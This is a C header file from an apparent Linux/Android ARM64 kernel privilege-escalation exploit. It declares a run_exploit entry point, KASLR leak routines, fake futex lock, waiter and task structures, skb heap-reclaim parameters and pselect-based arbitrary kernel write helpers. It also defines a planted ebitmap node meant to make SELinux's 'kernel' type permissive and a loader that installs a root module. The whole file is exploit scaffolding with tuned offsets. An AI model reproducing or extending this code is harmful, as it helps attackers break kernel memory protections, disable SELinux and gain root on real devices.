#ifndef COMMON_H
#define COMMON_H

#define _GNU_SOURCE
#define __ARM 1

#include "offset.h"

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#define PAGE_SHIFT 12
#define PAGE_SIZE (1UL << PAGE_SHIFT)
#define KS_PAGE_SIZE PAGE_SIZE
#define KS_PAGE_MASK (PAGE_SIZE - 1)

#include "kernelsnitch/utils.h"

#define SLIDE_KERNEL_PAGE_SETUP_ATTEMPTS 12
#define FOPS_KERNEL_PAGE_SETUP_ATTEMPTS 72
#define SKB_DATA_DELTA (-0xe80LL)

/* kmem_cache "mm_struct" object size (not sizeof):
 *   mm_size = sizeof(mm_struct) 0x388 + cpumask_size() 8 = 0x390
 *   SLAB_HWCACHE_ALIGN -> ALIGN(0x390, 64) = 0x3c0
 *   (kernel/fork.c mm_cachep + mm/slub.c calculate_sizes)
 * With 0x388 the KernelSnitch grid never hits a real mm_struct (seen: false
 * positive at phys 44GB -> fake_lock fault). */
#define MM_STRUCT_SZ 0x3c0
#define MM_ORDER 3
#define MM_PARTIALS 5
#define CORE 0
#define KSNITCH_COLLISIONS 6  /* 5 collision checks -> FP ~2^-55/candidate */

#define DIRECT_MAP_BASE P0_PAGE_OFFSET
#define DIRECT_MAP_END 0xffffffffc0000000ULL
#define KERNELSNITCH_IDENTITY_START DIRECT_MAP_BASE
#define KERNELSNITCH_IDENTITY_END DIRECT_MAP_END

#define LOCK_OFF 0x1350
#define W0_OFF 0x2220
#define FAKE_TASK_OFF 0x3200
/* fake structs for the /proc/self/maps leak (offsets relative to payload_base) */
#define LEAK_VMA_OFF   0x4000
#define LEAK_FILE_OFF  0x4100
#define LEAK_INODE_OFF 0x4200
#define LEAK_SB_OFF    0x4300
#define LEAK_D_OFF     0x4400
#define LEAK_D2_OFF    0x4500
#define LEAK_MNT_OFF   0x4600
#define LEAK_AS_OFF    0x4700  /* fake address_space for file->f_mapping */
/* fake ebitmap node (64B) planted in the payload page: points selinux_ss.
 * policydb.permissive_map at it so type "kernel" becomes permissive. */
#define SELINUX_EBITMAP_NODE_OFF 0x5000
#define SELINUX_EBITMAP_NODE_STRIDE 0x40
#define SELINUX_EBITMAP_NODES 16


#define ORDER3_SIZE (PAGE_SIZE << MM_ORDER)
#define SKB_SEND_SIZE (ORDER3_SIZE * 2)
#define SKB_RECLAIM_SIZE (ORDER3_SIZE - SKB_DATA_DELTA)
#define SKB_RECLAIM_SENDS 64

_Static_assert(SKB_SEND_SIZE == 0x10000,
               "SKB_SEND_SIZE must remain 64 KiB");
_Static_assert(SKB_RECLAIM_SIZE == 0x8e80,
               "unexpected SKB_RECLAIM_SIZE");

#define FAKE_TASK_PRIO 120
#define FAKE_WAITER_PRIO 130
#ifndef FAKE_TASK_UCLAMP_REQ_OFF
#define FAKE_TASK_UCLAMP_REQ_OFF 0x350
#endif
#ifndef FAKE_TASK_UCLAMP_OFF
#define FAKE_TASK_UCLAMP_OFF 0x358
#endif
#define FAKE_UCLAMP_ACTIVE_BIT 16
#define FAKE_UCLAMP_MIN_ACTIVE (1U << FAKE_UCLAMP_ACTIVE_BIT)
#define FAKE_UCLAMP_MAX_ACTIVE \
  (1024U | (19U << 11) | (1U << FAKE_UCLAMP_ACTIVE_BIT))

#define P0_KERNEL_PHYS_DELTA (P0_KERNEL_PHYS_LOAD - P0_PHYS_OFFSET)
#define P0_DATA_ALIAS_CONST(image_addr) \
  (P0_PAGE_OFFSET | ((image_addr) - KIMAGE_TEXT_BASE + P0_KERNEL_PHYS_DELTA))

#define CONSUMER_CORE (CORE + 1)
#define CONSUMER_MAX_CALLS 1
#define PSELECT_ROUTE_NFDS 320
#define PSELECT_CONSUMER_NICE 19
#define PSELECT_CONSUMER_BURST_CALLS 1
#define PSELECT_ENTER_DELAY_USEC 50000
#define PSELECT_TIMEOUT_SEC 5
#define ROUTE_WAIT_SECONDS 8

#define SLIDE_NFULNL_LOGGER \
  P0_DATA_ALIAS_CONST(SLIDE_NFULNL_LOGGER_IMAGE)
#define SLIDE_LOGGERS_0_1 \
  P0_DATA_ALIAS_CONST(SLIDE_LOGGERS_0_1_IMAGE)
#define SLIDE_RANDOM_BOOT_ID_DATA \
  P0_DATA_ALIAS_CONST(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE)
#define SLIDE_INIT_TASK P0_DATA_ALIAS_CONST(SLIDE_INIT_TASK_IMAGE)
#define SLIDE_ROOT_TASK_GROUP \
  P0_DATA_ALIAS_CONST(SLIDE_ROOT_TASK_GROUP_IMAGE)
#define SLIDE_RANDOM_TABLE_ALIAS \
  P0_DATA_ALIAS_CONST(RANDOM_TABLE_IMAGE)
#define SLIDE_RANDOM_TABLE_UUID_DATA_FIELD_ALIAS \
  P0_DATA_ALIAS_CONST(RANDOM_TABLE_UUID_DATA_FIELD_IMAGE)

#define PAGE_PAYLOAD_FOPS 0
#define PAGE_PAYLOAD_SLIDE 1

struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};

struct mm_ctx {
  size_t mm_cnt;
  int *memfds;
};

extern uintptr_t page_base;
extern uintptr_t leaked_mm_struct;
extern uintptr_t slide_own_mm;
extern uintptr_t fake_lock;
extern uintptr_t fake_w0;
extern uintptr_t fake_task;
extern uintptr_t pselect_custom_target;
extern uintptr_t pselect_custom_value;
extern int pselect_custom_shape;
extern int direct_root_cpu;

extern uint32_t f_wait;
extern uint32_t f_pi_target;
extern uint32_t f_pi_chain;
extern atomic_int waiter_ready;
extern atomic_int waiter_waiting;
extern atomic_int owner_started;
extern atomic_int owner_chain_done;
extern atomic_int route_done;
extern atomic_int waiter_tid;
extern atomic_int punch_consume_go;
extern atomic_int punch_consume_stop;
extern atomic_int consumer_calls;
extern atomic_int consumer_success;
extern atomic_int main_route_delay_usec;

extern uint64_t kaslr_base;
extern uint64_t kaslr_slide;

int run_exploit(int argc, char **argv);

/* Load the embedded/on-disk SukiSU-Nova LKM (late-load) and install ksud. */
int ksu_late_load(void);
int init_direct_root_cpu(void);
int restore_initial_affinity(void);
void read_first_line(const char *path, char *buf, size_t len);
void log_startup_context(void);
void log_slide_child_context(void);
void disable_rseq_for_thread(void);
long futex_op(
    uint32_t *uaddr, int op, uint32_t val,
    const struct timespec *timeout, uint32_t *uaddr2, uint32_t val3);
long sched_setattr_tid(int tid, int nice_value);

uintptr_t slide_leak_own_mm(void);
uintptr_t p0_alias_image_offset(uintptr_t data_alias);
uintptr_t kaslr_image_addr(uintptr_t image_addr);
uintptr_t text_addr(uintptr_t image_addr);
uintptr_t canon_addr(uintptr_t image_addr);
uintptr_t pselect_write_value(void);
uintptr_t pselect_write_target(void);
int pselect_write_shape(void);
void set_pselect_write(uintptr_t target, uintptr_t value, int shape);
void put64(unsigned char *p, size_t off, uint64_t value);
void put32(unsigned char *p, size_t off, uint32_t value);

void close_reclaim_sockets(void);
void cleanup_page_prepare_state(void);
int prepare_skb_payload(uintptr_t base, int payload_mode);
uintptr_t prepare_good_kernel_page(int payload_mode);

int make_blocked_tcp_carrier(void);
int carrier_sendmsg_block(int fd, const void *name, size_t namelen);
int wait_thread_sleeping(int tid, int max_polls);
/* true only when tid is asleep inside sendmsg (fake waiter already copied) */
int wait_thread_sendmsg_blocked(int tid, int max_polls);
void fdset_put_word(fd_set *set, int word, uint64_t value);
uint64_t fdset_get_word(const fd_set *set, int word);
void do_pselect_fake_lock_route(void);
void reset_main_route_state(void);
void run_main_route_threads(void);

int slide_pselect_words_per_set(void);
int slide_pselect_put_global_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int global_word, uint64_t value);
void slide_pselect_put_waiter_word(
    fd_set *in, fd_set *out, fd_set *ex, int words_per_set,
    int waiter_word, int shift, uint64_t value, const char *name);
void prepare_slide_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex);
void open_slide_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd);
void slide_pselect_stack_copy(void);
int hex_value(char c);
int slide_leak_kernel_base(void);

int is_kernel_ptr(uintptr_t value);
int is_direct_ptr(uintptr_t value);
int direct_pselect_write_once(
    uintptr_t target, uintptr_t value, int shape, int idx);
int direct_pselect_write_followup_once(
    uintptr_t target, uintptr_t value, int shape, int idx,
    uintptr_t followup_target, int followup_idx);

#endif
